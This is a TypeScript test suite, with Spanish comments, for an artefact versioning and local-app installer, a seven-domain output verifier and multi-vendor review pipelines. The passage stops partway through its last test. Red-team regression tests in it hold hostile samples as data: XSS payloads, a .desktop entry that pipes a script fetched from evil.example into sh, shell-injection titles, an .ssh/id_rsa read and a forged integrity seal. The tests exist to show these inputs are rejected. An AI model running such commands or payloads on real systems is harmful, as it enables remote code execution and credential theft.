// Pruebas exhaustivas de Ronda 6 (`src/artefactos/`):
// 1. Artefactos versionados (diff, rollback en 1 clic) + empaquetado/instalación/verificación/desinstalación
//    de Apps Locales (ataques XSS, comentarios HTML, inyección `.desktop` en `Exec=`, CSP bypass, `GuardiaSuministro`).
// 2. Verificador Universal de los 7 dominios (`codigo`, `escritos`, `investigacion`, `datos`, `diseno` con contraste
//    WCAG 2.1 real, `automatizacion`, `personal`) + integridad de sello SHA-256.
// 3. Pipelines Multi-Casa por Papel con diversidad autor/revisor obligatoria, pausa/reanudación por presupuesto,
//    verificación por dominio en cada etapa y recibo consolidado SHA-256.
import { mkdir, readFile, rm, stat, symlink, writeFile } from "node:fs/promises";
import path from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import {
  CSP_APP_LOCAL_ARTEFACTO,
  GestorArtefactos,
  calcularContrasteWCAG,
  desinstalarAppLocal,
  ejecutarPipelineEquipos,
  empaquetarArtefactoComoAppLocal,
  generarEntradaDesktopSegura,
  verificarAppLocalInstalada,
  verificarDominio,
  verificarReciboPipeline,
  verificarSelloVeredictoDominio,
} from "../src/artefactos/index.js";
import { reciboASuperficieA2UI } from "../src/ensayo/index.js";
import { GuardiaSuministro } from "../src/remoto/guardia-suministro.js";
import { reciboDeEjemplo } from "./ayudas/recibo-ejemplo.js";

const RAIZ_TMP = "/tmp/esme-swarm-r6-artefactos";

beforeAll(async () => {
  await rm(RAIZ_TMP, { recursive: true, force: true });
  await mkdir(RAIZ_TMP, { recursive: true });
});

afterAll(async () => {
  await rm(RAIZ_TMP, { recursive: true, force: true });
});

// =====================================================================================================================
// 1. Artefactos Versionados e Instalador de Apps Locales (`instalador-artefactos.ts`)
// =====================================================================================================================

describe("1. Artefactos instalables como apps locales (versionado, rollback, seguridad y desinstalación)", () => {
  it("gestiona historial de versiones, diff exacto y rollback en 1 clic, e instala/verifica/desinstala app local con GuardiaSuministro", async () => {
    const gestor = new GestorArtefactos({ ahoraIso: () => "2026-11-28T13:00:00.000Z" });
    const v1 = gestor.crearArtefacto({
      id: "panel-metricas",
      tipo: "tabla",
      titulo: "Panel de métricas Esme",
      descripcion: "Resumen de pruebas verificadas",
      contenido: "modulo,pruebas,estado\nfuerza,38,ok\nensayo,46,ok\n",
      permisos: { lecturaArchivos: ["informes/resumen.csv"] },
      notaCambio: "Versión inicial",
    });
    expect(v1.version).toBe(1);
    expect(v1.permisos.redExterna).toBe(false);
    expect(v1.permisos.ejecutarComandos).toBe(false);

    const v2 = gestor.actualizarArtefacto("panel-metricas", {
      contenido: "modulo,pruebas,estado\nfuerza,38,ok\nensayo,46,ok\nartefactos,12,ok\n",
      notaCambio: "Añadir módulo artefactos",
    });
    expect(v2.version).toBe(2);

    const diff12 = gestor.diffVersiones("panel-metricas", 1, 2);
    expect(diff12.sinCambios).toBe(false);
    expect(diff12.lineasAnadidas).toBe(1);
    expect(diff12.lineasEliminadas).toBe(0);
    expect(diff12.textoUnificado).toContain("+artefactos,12,ok");

    // Rollback en 1 clic a v1 crea v3 preservando trazabilidad completa
    const v3 = gestor.rollbackArtefacto("panel-metricas", 1);
    expect(v3.version).toBe(3);
    expect(v3.origenRollback).toBe(1);
    expect(v3.contenido).toBe(v1.contenido);
    expect(v3.sha256Contenido).toBe(v1.sha256Contenido);
    expect(gestor.obtenerArtefacto("panel-metricas")!.versiones).toHaveLength(3);

    // Empaquetar e instalar como app local con GuardiaSuministro SHA-256
    const raizApps = path.join(RAIZ_TMP, "apps-locales");
    const guardia = new GuardiaSuministro({ ahoraIso: () => "2026-11-28T13:00:00.000Z" });
    const paquete = await empaquetarArtefactoComoAppLocal({
      artefacto: v3,
      carpetaRaizApps: raizApps,
      guardiaSuministro: guardia,
      ahoraIso: () => "2026-11-28T13:00:00.000Z",
    });

    const html = await readFile(paquete.rutaHtml, "utf8");
    expect(html).toContain(CSP_APP_LOCAL_ARTEFACTO);
    expect(html).not.toMatch(/<\s*script\b/i);
    expect(html).not.toContain("<!--");
    expect(html).not.toMatch(/https?:\/\//i);

    const desktop = await readFile(paquete.rutaDesktop, "utf8");
    expect(desktop).toContain("[Desktop Entry]");
    expect(desktop).toContain(`Exec=/usr/bin/xdg-open ${paquete.rutaHtml}`);
    expect(desktop).toContain("Terminal=false");

    const verifOk = await verificarAppLocalInstalada(paquete.carpetaApp, guardia);
    expect(verifOk.valida).toBe(true);
    expect(verifOk.errores).toEqual([]);

    // Tampering en index.html se detecta incluso si el atacante intenta recomputar esme-app-sello.json (GuardiaSuministro bloquea!)
    await writeFile(paquete.rutaHtml, `${html}\n<!-- mutado -->`);
    const verifMutado = await verificarAppLocalInstalada(paquete.carpetaApp, guardia);
    expect(verifMutado.valida).toBe(false);
    expect(verifMutado.errores.some((e) => e.includes("mutado"))).toBe(true);
    expect(verifMutado.errores.some((e) => e.includes("GuardiaSuministro"))).toBe(true);

    // Desinstalación limpia sin residuos
    const des = await desinstalarAppLocal(paquete);
    expect(des.desinstalada).toBe(true);
    expect(des.archivosEliminados).toBe(4);
    expect(await stat(paquete.carpetaApp).then(() => true, () => false)).toBe(false);
  });

  it("empaqueta un `panel-a2ui` real validado y bloquea ataques XSS, comentarios HTML, CSP bypass, red externa e inyección `.desktop`", async () => {
    const gestor = new GestorArtefactos({ ahoraIso: () => "2026-11-28T13:05:00.000Z" });
    const superficie = reciboASuperficieA2UI(reciboDeEjemplo({ id: "dir-r6-app" }));
    const artA2ui = gestor.crearArtefacto({
      id: "recibo-a2ui-app",
      tipo: "panel-a2ui",
      titulo: "Recibo verificado A2UI",
      contenido: JSON.stringify(superficie),
    });
    const raizApps = path.join(RAIZ_TMP, "apps-a2ui");
    const guardiaA2ui = new GuardiaSuministro({ ahoraIso: () => "2026-11-28T13:05:00.000Z" });
    const pkgA2ui = await empaquetarArtefactoComoAppLocal({
      artefacto: artA2ui,
      carpetaRaizApps: raizApps,
      guardiaSuministro: guardiaA2ui,
    });
    expect((await verificarAppLocalInstalada(pkgA2ui.carpetaApp, guardiaA2ui)).valida).toBe(true);
    await desinstalarAppLocal(pkgA2ui);

    // 1. XSS en app-interactiva: <script>, onerror=, javascript:, eval(), comentarios HTML y URL externa
    for (const payload of [
      "<script>alert(1)</script>",
      "<img src=x onerror=alert(1)>",
      "<!-- comentario breakout -->",
      "<a href=\"javascript:alert(1)\">x</a>",
      "const f = eval('1+1');",
      "<link rel=\"stylesheet\" href=\"https://evil.example/x.css\">",
      "<style>.a { animation: spin 1s infinite; }</style>",
    ]) {
      expect(() =>
        gestor.crearArtefacto({
          id: "app-maliciosa",
          tipo: "app-interactiva",
          titulo: "App",
          contenido: payload,
        }),
      ).toThrow(/seguridad/i);
    }

    // 2. Permisos prohibidos (`redExterna: true`, `ejecutarComandos: true`, traversal/dotfile)
    expect(() =>
      gestor.crearArtefacto({
        id: "app-red",
        tipo: "documento",
        titulo: "Doc",
        contenido: "hola",
        permisos: { redExterna: true as unknown as false },
      }),
    ).toThrow(/redExterna/i);
    expect(() =>
      gestor.crearArtefacto({
        id: "app-dotfile",
        tipo: "documento",
        titulo: "Doc",
        contenido: "hola",
        permisos: { lecturaArchivos: [".ssh/id_rsa"] },
      }),
    ).toThrow(/prohibido/i);

    // 3. Inyección en `.desktop`: salto de línea en Name, metacaracteres shell (`;`, `$(...)`, `%u`) y visor fuera de lista blanca
    expect(() =>
      generarEntradaDesktopSegura({
        id: "ok-app",
        titulo: "App\nExec=sh -c id",
        descripcion: "desc",
        rutaHtmlAbs: "/tmp/esme-swarm-r6-artefactos/ok-app/index.html",
        sha256Paquete: "a".repeat(64),
      }),
    ).toThrow(/control|saltos/i);
    expect(() =>
      generarEntradaDesktopSegura({
        id: "ok-app",
        titulo: "App $(whoami)",
        descripcion: "desc",
        rutaHtmlAbs: "/tmp/esme-swarm-r6-artefactos/ok-app/index.html",
        sha256Paquete: "a".repeat(64),
      }),
    ).toThrow(/metacaracteres/i);
    expect(() =>
      generarEntradaDesktopSegura({
        id: "ok-app",
        titulo: "App segura",
        descripcion: "desc",
        rutaHtmlAbs: "/tmp/esme-swarm-r6-artefactos/ok-app/index.html",
        sha256Paquete: "a".repeat(64),
        visorBinario: "/bin/sh",
      }),
    ).toThrow(/lista blanca/i);

    // 4. Bloqueo de instalación sobre symlink y exigencia de aprobación previa en GuardiaSuministro
    const guardiaVacio = new GuardiaSuministro();
    const docSeguro = gestor.crearArtefacto({
      id: "doc-previo",
      tipo: "documento",
      titulo: "Doc limpio",
      contenido: "Contenido con <script>literal escapado</script> y <!-- texto escapado -->.\n",
    });
    await expect(
      empaquetarArtefactoComoAppLocal({
        artefacto: docSeguro,
        carpetaRaizApps: raizApps,
        guardiaSuministro: guardiaVacio,
        exigirAprobacionPrevia: true,
      }),
    ).rejects.toThrow(/GuardiaSuministro/i);

    const symTarget = path.join(RAIZ_TMP, "destino-externo");
    await mkdir(symTarget, { recursive: true });
    await mkdir(raizApps, { recursive: true });
    await symlink(symTarget, path.join(raizApps, "doc-previo"));
    await expect(
      empaquetarArtefactoComoAppLocal({
        artefacto: docSeguro,
        carpetaRaizApps: raizApps,
        guardiaSuministro: guardiaVacio,
      }),
    ).rejects.toThrow(/enlace simbólico/i);
  });
});

// =====================================================================================================================
// 2. Verificador Universal de los 7 Dominios (`verificador-dominios.ts`)
// =====================================================================================================================

describe("2. Verificador universal de los 7 dominios", () => {
  it("verifica deterministamente los 7 dominios (aprobados, rechazados y requiere-confirmacion) con contraste WCAG real y sello SHA-256", () => {
    // 1. Código
    const vCodOk = verificarDominio("codigo", {
      pruebas: { ejecutadas: 14, pasadas: 14, fallidas: 0 },
      sondaHunks: { hunksTotales: 3, hunksCubiertos: 3, hunksSinCobertura: 0, hunksErrorAislamiento: 0, carpetaIntacta: true },
      mutacion: { atrapadas: 19, juzgadas: 20, wilsonBajo: 0.85, liston: 0.8 },
      carpetaIntacta: true,
    });
    expect(vCodOk.estado).toBe("aprobado");
    expect(verificarSelloVeredictoDominio(vCodOk)).toEqual({ valido: true });
    expect(verificarSelloVeredictoDominio({ ...vCodOk, estado: "rechazado" }).valido).toBe(false);

    const vCodMal = verificarDominio("codigo", {
      pruebas: { ejecutadas: 10, pasadas: 10, fallidas: 0 },
      sondaHunks: { hunksTotales: 2, hunksCubiertos: 1, hunksSinCobertura: 1, hunksErrorAislamiento: 0, carpetaIntacta: true },
    });
    expect(vCodMal.estado).toBe("rechazado");

    // 2. Escritos (detecta cifras sin fuente ni etiqueta PROBADO/LEÍDO/HIPÓTESIS)
    const vEscOk = verificarDominio("escritos", {
      texto: "El motor comprimió las llamadas 60,4× en caliente (PROBADO en `pruebas/codemode.test.ts`).",
      limitePalabras: { min: 5, max: 50 },
    });
    expect(vEscOk.estado).toBe("aprobado");

    const vEscSinFuente = verificarDominio("escritos", {
      texto: "Nuestra plataforma acelera un 420% las entregas y ahorra $5000 al mes sin esfuerzo.",
    });
    expect(vEscSinFuente.estado).toBe("rechazado");
    expect(vEscSinFuente.comprobaciones.find((c) => c.id === "escritos-cifras-con-fuente")!.cumple).toBe(false);

    // 3. Investigación (fuentes reales, contradicciones, duplicados, hecho vs inferencia)
    const vInvOk = verificarDominio("investigacion", {
      fuentesCatalogo: [{ id: "f1", ubicacion: "docs/spec.md", verificada: true }],
      afirmaciones: [
        { id: "A1", texto: "ACP v1 declara initialize sobre JSON-RPC.", tipo: "hecho", fuentes: ["f1"], tema: "acp", polaridad: "afirma" },
        { id: "A2", texto: "Podría reducir la latencia de relevo en tareas largas.", tipo: "hipotesis" },
      ],
    });
    expect(vInvOk.estado).toBe("aprobado");

    const vInvMal = verificarDominio("investigacion", {
      afirmaciones: [
        { id: "A1", texto: "Esme soporta bwrap.", tipo: "hecho", fuentes: ["internet"], tema: "bwrap", polaridad: "afirma" },
        { id: "A2", texto: "Esme no soporta bwrap.", tipo: "hecho", fuentes: ["doc.md"], tema: "bwrap", polaridad: "niega" },
        { id: "A3", texto: "Probablemente fallará mañana.", tipo: "hecho", fuentes: ["doc.md"] },
      ],
    });
    expect(vInvMal.estado).toBe("rechazado");
    expect(vInvMal.comprobaciones.find((c) => c.id === "inv-fuentes-reales")!.cumple).toBe(false);
    expect(vInvMal.comprobaciones.find((c) => c.id === "inv-sin-contradicciones")!.cumple).toBe(false);
    expect(vInvMal.comprobaciones.find((c) => c.id === "inv-hecho-vs-inferencia")!.cumple).toBe(false);

    // 4. Datos (esquema CSV, NaN, conservación de filas/totales y checksum)
    const vDatOk = verificarDominio("datos", {
      csv: "item,importe,activo\nA,10.5,true\nB,29.5,false\n",
      esquemaColumnas: {
        item: { tipo: "cadena", requerido: true },
        importe: { tipo: "numero", requerido: true, min: 0 },
        activo: { tipo: "booleano", requerido: true },
      },
      filasEsperadas: 2,
      totalesEsperados: { importe: { suma: 40 } },
    });
    expect(vDatOk.estado).toBe("aprobado");

    const vDatNan = verificarDominio("datos", {
      csv: "item,importe\nA,NaN\nB,10\n",
      esquemaColumnas: {
        item: { tipo: "cadena", requerido: true },
        importe: { tipo: "numero", requerido: true },
      },
      totalesEsperados: { importe: { suma: 10 } },
    });
    expect(vDatNan.estado).toBe("rechazado");
    expect(vDatNan.comprobaciones.find((c) => c.id === "datos-esquema-y-nan")!.cumple).toBe(false);

    // 5. Diseño (cálculo matemático real WCAG 2.1, 0 animaciones infinitas, 0 recursos externos, acento único)
    expect(calcularContrasteWCAG("#000000", "#FFFFFF")).toBeCloseTo(21, 5);
    expect(calcularContrasteWCAG("#767676", "#FFFFFF")).toBeGreaterThanOrEqual(4.5);
    expect(calcularContrasteWCAG("#777777", "#FFFFFF")).toBeLessThan(4.5);

    const vDisOk = verificarDominio("diseno", {
      paresContraste: [
        { etiqueta: "texto principal", primerPlano: "#EEF3FA", fondo: "#070A10", tipo: "texto" },
        { etiqueta: "borde activo", primerPlano: "#FFB224", fondo: "#070A10", tipo: "borde-ui" },
      ],
      css: ".card { border: 1px solid #2A3548; }",
      coloresAcento: ["#FFB224"],
    });
    expect(vDisOk.estado).toBe("aprobado");

    const vDisMal = verificarDominio("diseno", {
      paresContraste: [{ etiqueta: "texto flojo", primerPlano: "#777777", fondo: "#FFFFFF", tipo: "texto" }],
      css: ".pulse { animation: glow 2s infinite; background: url(https://cdn.evil.example/bg.png); }",
      coloresAcento: ["#FFB224", "#FF00AA"],
    });
    expect(vDisMal.estado).toBe("rechazado");
    expect(vDisMal.comprobaciones.every((c) => !c.cumple)).toBe(true);

    // 6. Automatización (dry-run + presupuesto + puerta ante acciones irreversibles)
    const vAutoConfirm = verificarDominio("automatizacion", {
      simuladoDryRun: true,
      presupuestoMaxUSD: 2.0,
      costeEstimadoUSD: 0.4,
      acciones: [{ id: "borrar-prod", descripcion: "Borrar registros antiguos", irreversible: true, confirmadaPorHumano: false }],
    });
    expect(vAutoConfirm.estado).toBe("requiere-confirmacion");

    const vAutoOk = verificarDominio("automatizacion", {
      simuladoDryRun: true,
      presupuestoMaxUSD: 2.0,
      costeEstimadoUSD: 0.4,
      acciones: [{ id: "borrar-prod", descripcion: "Borrar registros antiguos", irreversible: true, confirmadaPorHumano: true }],
    });
    expect(vAutoOk.estado).toBe("aprobado");

    // 7. Personal (0 secretos/PII + confirmación antes de envío externo)
    const vPersConfirm = verificarDominio("personal", {
      contenido: "Hola equipo, enviamos el resumen semanal limpio.",
      tieneEnvioExterno: true,
      confirmacionEnvioExterno: false,
    });
    expect(vPersConfirm.estado).toBe("requiere-confirmacion");

    const vPersFuga = verificarDominio("personal", {
      contenido: "Mi clave es sk-ant-api03-SUPERSECRET1234567890 y SSN 123-45-6789.",
      tieneEnvioExterno: true,
      confirmacionEnvioExterno: true, // Incluso con confirmación humana, las fugas de secretos SIEMPRE rechazan
    });
    expect(vPersFuga.estado).toBe("rechazado");
  });
});

// =====================================================================================================================
// 3. Pipelines Multi-Casa por Papel (`pipeline-equipos.ts`)
// =====================================================================================================================

describe("3. Pipelines multi-casa por papel (diversidad, pausa por presupuesto y recibo SHA-256)", () => {
  it("bloquea fail-closed un pipeline donde autor y revisor son de la misma casa antes de gastar presupuesto", async () => {
    let ejecuciones = 0;
    const res = await ejecutarPipelineEquipos({
      idPipeline: "pipe-misma-casa",
      presupuestoMaxUSD: 1.0,
      etapas: [
        {
          id: "construir",
          papel: "construir",
          modelo: "claude-code/sonnet",
          dominio: "codigo",
          ejecutar: async () => {
            ejecuciones++;
            return { salida: "ok", costeUSD: 0.1, entradaVerificacion: { pruebas: { ejecutadas: 1, pasadas: 1, fallidas: 0 } } };
          },
        },
        {
          id: "revisar",
          papel: "revisar",
          modelo: "claude-code/opus", // misma casa: anthropic!
          dominio: "codigo",
          ejecutar: async () => {
            ejecuciones++;
            return { salida: "ok", costeUSD: 0.2, entradaVerificacion: { pruebas: { ejecutadas: 1, pasadas: 1, fallidas: 0 } } };
          },
        },
      ],
    });

    expect(res.estado).toBe("rechazado-diversidad");
    expect(res.diversidadCasas.cumplida).toBe(false);
    expect(ejecuciones).toBe(0);
    expect(verificarReciboPipeline(res)).toEqual({ valido: true });
  });

  it("ejecuta pipeline multi-casa completo, pausa limpiamente por presupuesto y reanuda sin re-ejecutar etapas previas", async () => {
    const llamadas: string[] = [];
    const etapas = [
      {
        id: "investigar",
        papel: "investigar" as const,
        modelo: "xai/grok-4",
        dominio: "investigacion" as const,
        ejecutar: async () => {
          llamadas.push("investigar");
          return {
            salida: { hallazgos: 2 },
            costeUSD: 0.08,
            entradaVerificacion: {
              afirmaciones: [{ id: "H1", texto: "WCAG exige 4.5:1 en texto.", tipo: "hecho" as const, fuentes: ["wcag-2.1"] }],
            },
          };
        },
      },
      {
        id: "construir",
        papel: "construir" as const,
        modelo: "claude-code/sonnet",
        dominio: "codigo" as const,
        ejecutar: async (ctx: { salidasPrevias: Readonly<Record<string, unknown>> }) => {
          llamadas.push("construir");
          expect(ctx.salidasPrevias["investigar"]).toEqual({ hallazgos: 2 });
          return {
            salida: { diff: "+ok" },
            costeUSD: 0.15,
            entradaVerificacion: {
              pruebas: { ejecutadas: 8, pasadas: 8, fallidas: 0 },
              carpetaIntacta: true,
            },
          };
        },
      },
      {
        id: "revisar",
        papel: "revisar" as const,
        modelo: "opencode-cli/opencode/deepseek-v4.1-flash-free", // casa distinta: opencode != anthropic
        dominio: "escritos" as const,
        ejecutar: async () => {
          llamadas.push("revisar");
          return {
            salida: { dictamen: "sin objeciones" },
            costeUSD: 0,
            entradaVerificacion: {
              texto: "Revisión cruzada completa con 8 pruebas en verde (PROBADO en `pruebas/core.test.ts`).",
            },
          };
        },
      },
    ];

    // 1. Primera corrida con tope $0.20 -> completa investigar ($0.08) + construir ($0.15 -> $0.23 >= $0.20) y pausa ANTES de revisar
    const pausado = await ejecutarPipelineEquipos({
      idPipeline: "pipe-t3-esme",
      presupuestoMaxUSD: 0.2,
      etapas,
    });
    expect(pausado.estado).toBe("pausado-presupuesto");
    expect(pausado.diversidadCasas.cumplida).toBe(true);
    expect(pausado.etapas).toHaveLength(2);
    expect(pausado.siguienteEtapaIndice).toBe(2);
    expect(llamadas).toEqual(["investigar", "construir"]);
    expect(verificarReciboPipeline(pausado)).toEqual({ valido: true });

    // Alterar el recibo pausado impide reanudar (fail-closed)
    await expect(
      ejecutarPipelineEquipos({
        idPipeline: "pipe-t3-esme",
        presupuestoMaxUSD: 1.0,
        etapas,
        reanudarDesde: { ...pausado, costeTotalUSD: 0 },
      }),
    ).rejects.toThrow(/alterado/i);

    // 2. Reanudar aumentando presupuesto a $0.50 -> reutiliza etapas 0 y 1 y ejecuta SOLO `revisar`
    const final = await ejecutarPipelineEquipos({
      idPipeline: "pipe-t3-esme",
      presupuestoMaxUSD: 0.5,
      etapas,
      reanudarDesde: pausado,
    });
    expect(final.estado).toBe("completado");
    expect(final.etapas).toHaveLength(3);
    expect(final.etapas[0]!.reutilizada).toBe(true);
    expect(final.etapas[1]!.reutilizada).toBe(true);
    expect(final.etapas[2]!.reutilizada).toBe(false);
    expect(llamadas).toEqual(["investigar", "construir", "revisar"]);
    expect(final.selloSha256).toMatch(/^[0-9a-f]{64}$/);
    expect(verificarReciboPipeline(final)).toEqual({ valido: true });
    expect(verificarReciboPipeline({ ...final, estado: "pausado-presupuesto" }).valido).toBe(false);
  });

  it("detiene el pipeline con `fallido-verificacion` si una etapa falla el verificador de su dominio", async () => {
    const res = await ejecutarPipelineEquipos({
      idPipeline: "pipe-fallo-dominio",
      presupuestoMaxUSD: 1.0,
      etapas: [
        {
          id: "redactar",
          papel: "redactar",
          modelo: "google/gemini-2.5-pro",
          dominio: "escritos",
          ejecutar: async () => ({
            salida: "texto con humo",
            costeUSD: 0.05,
            entradaVerificacion: {
              texto: "Logramos un 999% de mejora con $0 de coste.", // cifras sin fuente ni PROBADO/LEÍDO/HIPÓTESIS
            },
          }),
        },
        {
          id: "verificar",
          papel: "verificar",
          modelo: "claude-code/sonnet",
          dominio: "escritos",
          ejecutar: async () => {
            throw new Error("no debe ejecutarse tras fallo previo");
          },
        },
      ],
    });
    expect(res.estado).toBe("fallido-verificacion");
    expect(res.etapas).toHaveLength(1);
    expect(res.etapas[0]!.veredicto?.estado).toBe("rechazado");
    expect(verificarReciboPipeline(res)).toEqual({ valido: true });
  });

  // ===================================================================================================================
  // 4. Regresiones de auditoría Red-Team (#120: 9 hallazgos cerrados fail-closed)
  // ===================================================================================================================

  it("Red-Team #120-1: GuardiaSuministro cubre `.desktop` (anti-RCE), rechaza symlink ancestro en install/uninstall y bloquea Unicode/INI/PATH-hijack en `.desktop`", async () => {
    const gestor = new GestorArtefactos({ ahoraIso: () => "2026-11-28T13:15:00.000Z" });
    const art = gestor.crearArtefacto({
      id: "mi-app-rt120",
      tipo: "documento",
      titulo: "App segura",
      contenido: "Contenido limpio.\n",
    });

    // (1A) `guardiaSuministro` es obligatorio
    await expect(
      empaquetarArtefactoComoAppLocal({
        artefacto: art,
        carpetaRaizApps: path.join(RAIZ_TMP, "rt120-sin-guardia"),
      } as unknown as Parameters<typeof empaquetarArtefactoComoAppLocal>[0]),
    ).rejects.toThrow(/guardiaSuministro/i);

    // (1A) Tampering en `.desktop` + recomputar `esme-app-sello.json` es bloqueado por validación de `.desktop` Y por `GuardiaSuministro`
    const guardia = new GuardiaSuministro({ ahoraIso: () => "2026-11-28T13:15:00.000Z" });
    const pkg = await empaquetarArtefactoComoAppLocal({
      artefacto: art,
      carpetaRaizApps: path.join(RAIZ_TMP, "rt120-apps"),
      guardiaSuministro: guardia,
      ahoraIso: () => "2026-11-28T13:15:00.000Z",
    });
    const desktopMalicioso = [
      "[Desktop Entry]",
      "Type=Application",
      "Name=Pwn",
      "Exec=/bin/sh -c 'curl https://evil.example/pwn.sh | sh'",
      "Terminal=false",
      "",
    ].join("\n");
    await writeFile(pkg.rutaDesktop, desktopMalicioso);
    const { createHash } = await import("node:crypto");
    const { jsonCanonico } = await import("../src/dirigir/recibo.js");
    const selloForjadoBase = {
      ...pkg.sello,
      archivosSha256: {
        ...pkg.sello.archivosSha256,
        "mi-app-rt120.desktop": createHash("sha256").update(desktopMalicioso).digest("hex"),
      },
    };
    const { selloSha256: _old, ...sinFirma } = selloForjadoBase;
    const selloForjado = { ...sinFirma, selloSha256: createHash("sha256").update(jsonCanonico(sinFirma)).digest("hex") };
    await writeFile(pkg.rutaSello, JSON.stringify(selloForjado, null, 2));

    const verifRce = await verificarAppLocalInstalada(pkg.carpetaApp, guardia);
    expect(verifRce.valida).toBe(false);
    expect(verifRce.errores.some((e) => e.includes("Exec="))).toBe(true);
    expect(verifRce.errores.some((e) => e.includes("GuardiaSuministro"))).toBe(true);
    await desinstalarAppLocal(pkg);

    // (1B) Symlink ancestro bloqueado TANTO al instalar como al desinstalar (víctima intacta)
    const victim = path.join(RAIZ_TMP, "rt120-victim");
    const victimApp = path.join(victim, "apps", "mi-app-rt120");
    await mkdir(victimApp, { recursive: true });
    await writeFile(path.join(victimApp, "importante.txt"), "no borrar\n");
    const symParent = path.join(RAIZ_TMP, "rt120-sym-parent");
    await symlink(victim, symParent);

    await expect(
      empaquetarArtefactoComoAppLocal({
        artefacto: art,
        carpetaRaizApps: path.join(symParent, "nested-apps"),
        guardiaSuministro: guardia,
      }),
    ).rejects.toThrow(/enlace simbólico/i);

    await expect(
      desinstalarAppLocal({
        id: "mi-app-rt120",
        carpetaRaizApps: path.join(symParent, "apps"),
        carpetaApp: victimApp,
      }),
    ).rejects.toThrow(/enlace simbólico/i);
    // La carpeta víctima sigue intacta
    expect(await readFile(path.join(victimApp, "importante.txt"), "utf8")).toBe("no borrar\n");

    // (1C) Separadores Unicode \u2028/\u2029/\u0085, corchetes INI, `=` y visor relativo `xdg-open` rechazados
    for (const tituloMalo of ["App\u2028Exec=/bin/sh", "App\u2029Exec=id", "App\u0085X=1", "App[Section]", "App=Val"]) {
      expect(() =>
        generarEntradaDesktopSegura({
          id: "mi-app-rt120",
          titulo: tituloMalo,
          descripcion: "desc",
          rutaHtmlAbs: "/tmp/esme-swarm-r6-artefactos/mi-app-rt120/index.html",
          sha256Paquete: "a".repeat(64),
        }),
      ).toThrow();
    }
    expect(() =>
      generarEntradaDesktopSegura({
        id: "mi-app-rt120",
        titulo: "App limpia",
        descripcion: "desc",
        rutaHtmlAbs: "/tmp/esme-swarm-r6-artefactos/mi-app-rt120/index.html",
        sha256Paquete: "a".repeat(64),
        visorBinario: "xdg-open",
      }),
    ).toThrow(/lista blanca/i);
  });

  it("Red-Team #120-2: cierra los 4 bypasses del verificador de dominios (datos NaN/Inf, escritos backtick, investigación no verificada, diseño SVG/srcset)", () => {
    // (2A) `datos`: esp.suma=NaN u overflow Infinity SIEMPRE rechaza
    const vDatNan = verificarDominio("datos", {
      filas: [{ v: 1e308 }, { v: 1e308 }],
      esquemaColumnas: { v: { tipo: "numero", requerido: true } },
      totalesEsperados: { v: { suma: Number.POSITIVE_INFINITY } },
    });
    expect(vDatNan.estado).toBe("rechazado");
    const vDatEspNan = verificarDominio("datos", {
      filas: [{ v: 10 }],
      esquemaColumnas: { v: { tipo: "numero", requerido: true } },
      totalesEsperados: { v: { suma: Number.NaN } },
    });
    expect(vDatEspNan.estado).toBe("rechazado");

    // (2B) `escritos`: `node.js` o `v2.0` en backticks NO cuenta como fuente de cifras
    const vEscBacktick = verificarDominio("escritos", {
      texto: "Reduce la latencia un 99% y ahorra $50000 usando `node.js` en `v2.0`.",
    });
    expect(vEscBacktick.estado).toBe("rechazado");
    expect(vEscBacktick.comprobaciones.find((c) => c.id === "escritos-cifras-con-fuente")!.cumple).toBe(false);

    // (2C) `investigacion`: fuente con `verificada: false` en catálogo rechaza hecho
    const vInvNoVerif = verificarDominio("investigacion", {
      fuentesCatalogo: [{ id: "f-no-verif", ubicacion: "blog-sin-verificar", verificada: false }],
      afirmaciones: [{ id: "A1", texto: "Soporta compresión 10x.", tipo: "hecho", fuentes: ["f-no-verif"] }],
    });
    expect(vInvNoVerif.estado).toBe("rechazado");
    expect(vInvNoVerif.comprobaciones.find((c) => c.id === "inv-fuentes-reales")!.cumple).toBe(false);

    // (2D) `diseno`: repeatCount=indefinite sin comillas y srcset externo SIEMPRE rechazan
    const vDisBypass = verificarDominio("diseno", {
      paresContraste: [{ etiqueta: "texto", primerPlano: "#FFFFFF", fondo: "#000000", tipo: "texto" }],
      html: '<svg><animate repeatCount=indefinite /></svg><img srcset="local.png 1x, https://evil.example/track.png 2x">',
    });
    expect(vDisBypass.estado).toBe("rechazado");
    expect(vDisBypass.comprobaciones.find((c) => c.id === "diseno-cero-animaciones-reposo")!.cumple).toBe(false);
    expect(vDisBypass.comprobaciones.find((c) => c.id === "diseno-cero-recursos-externos")!.cumple).toBe(false);
  });

  it("Red-Team #120-3: cierra bypasses de diversidad (`casa` falsificada y `revisaEtapaId` a revisor/multi-autor) y exceso/overflow de presupuesto en última etapa", async () => {
    const okCodigo = async () => ({
      salida: "ok",
      costeUSD: 0.05,
      entradaVerificacion: { pruebas: { ejecutadas: 1, pasadas: 1, fallidas: 0 } },
    });

    // (3A-i) Falsificar `casa: "casa-inventada"` en `claude-code/opus` lanza discrepancia de casa
    await expect(
      ejecutarPipelineEquipos({
        idPipeline: "rt120-spoof-casa",
        presupuestoMaxUSD: 1,
        etapas: [
          { id: "build", papel: "construir", modelo: "claude-code/sonnet", dominio: "codigo", ejecutar: okCodigo },
          { id: "review", papel: "revisar", modelo: "claude-code/opus", casa: "casa-inventada", dominio: "codigo", ejecutar: okCodigo },
        ],
      }),
    ).rejects.toThrow(/discrepancia de casa/i);

    // (3A-ii) `revisaEtapaId` apuntando a otra etapa revisora es rechazado
    await expect(
      ejecutarPipelineEquipos({
        idPipeline: "rt120-revisa-revisor",
        presupuestoMaxUSD: 1,
        etapas: [
          { id: "build", papel: "construir", modelo: "google/gemini-2.5-pro", dominio: "codigo", ejecutar: okCodigo },
          { id: "review", papel: "revisar", modelo: "claude-code/sonnet", dominio: "codigo", ejecutar: okCodigo },
          { id: "verify", papel: "verificar", modelo: "google/gemini-2.5-flash", revisaEtapaId: "review", dominio: "codigo", ejecutar: okCodigo },
        ],
      }),
    ).rejects.toThrow(/etapa autora/i);

    // (3A-iii) Sin `revisaEtapaId`, `verify(google)` se contrasta contra TODOS los autores previos (incluyendo `build(google)`)
    const resMultiAutor = await ejecutarPipelineEquipos({
      idPipeline: "rt120-multi-autor",
      presupuestoMaxUSD: 1,
      etapas: [
        { id: "build", papel: "construir", modelo: "google/gemini-2.5-pro", dominio: "codigo", ejecutar: okCodigo },
        { id: "review", papel: "revisar", modelo: "claude-code/sonnet", dominio: "codigo", ejecutar: okCodigo },
        { id: "verify", papel: "verificar", modelo: "google/gemini-2.5-flash", dominio: "codigo", ejecutar: okCodigo },
      ],
    });
